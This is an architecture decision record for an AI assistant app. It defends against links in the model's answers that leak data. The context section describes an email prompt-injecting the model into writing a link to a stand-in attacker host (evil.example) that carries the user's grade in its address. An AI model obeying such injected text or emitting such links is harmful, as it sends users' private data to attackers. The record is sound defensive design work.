# 0029. Links in answers show where they go

- **Status**: Accepted (Phase 4)
- **Date**: 2026-12-31
- **Requirements**: NFR-4, FR-27

## Context

Friday asks before *she* opens an address that nobody gave her
([ADR 0022](0022-web-access-built-in.md)), because an address can carry data out. A link in her
answer is the same thing with the user's click in between: an email could trick the model into
writing "[see your grades](https://evil.example/?g=A)". The app shows only the words.

## Decision

- **The same rule decides both.** A link that the user wrote, or that a search in that conversation
  found, opens at once. For any other, the app shows the whole address and asks.
- **fridayd applies it** and sends `known_links` with each answer in a transcript. The app only
  compares, and asks about whatever isn't in the list.
- **The CLI prints every address whole**, so it has nothing to ask.

## Consequences

- fridayd remembers what searches found until it restarts. After that, and while an answer is still
  being written, links ask. Forgetting never opens anything.
- Links that you open with "Open in Moodle" and the like come from the account, not from the model,
  and open at once.

## Alternatives considered

- **Always asking**: people stop reading a question that's always there.
- **Trusting known sites instead of exact addresses**: the data travels in the rest of the address.
